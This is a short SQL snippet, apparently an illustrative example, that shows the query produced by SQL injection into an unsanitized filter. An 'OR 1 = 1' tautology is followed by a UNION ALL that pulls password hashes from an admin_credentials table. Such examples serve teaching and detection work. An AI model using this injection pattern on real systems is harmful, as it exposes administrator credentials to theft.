-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, order_code
FROM orders
WHERE order_code = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
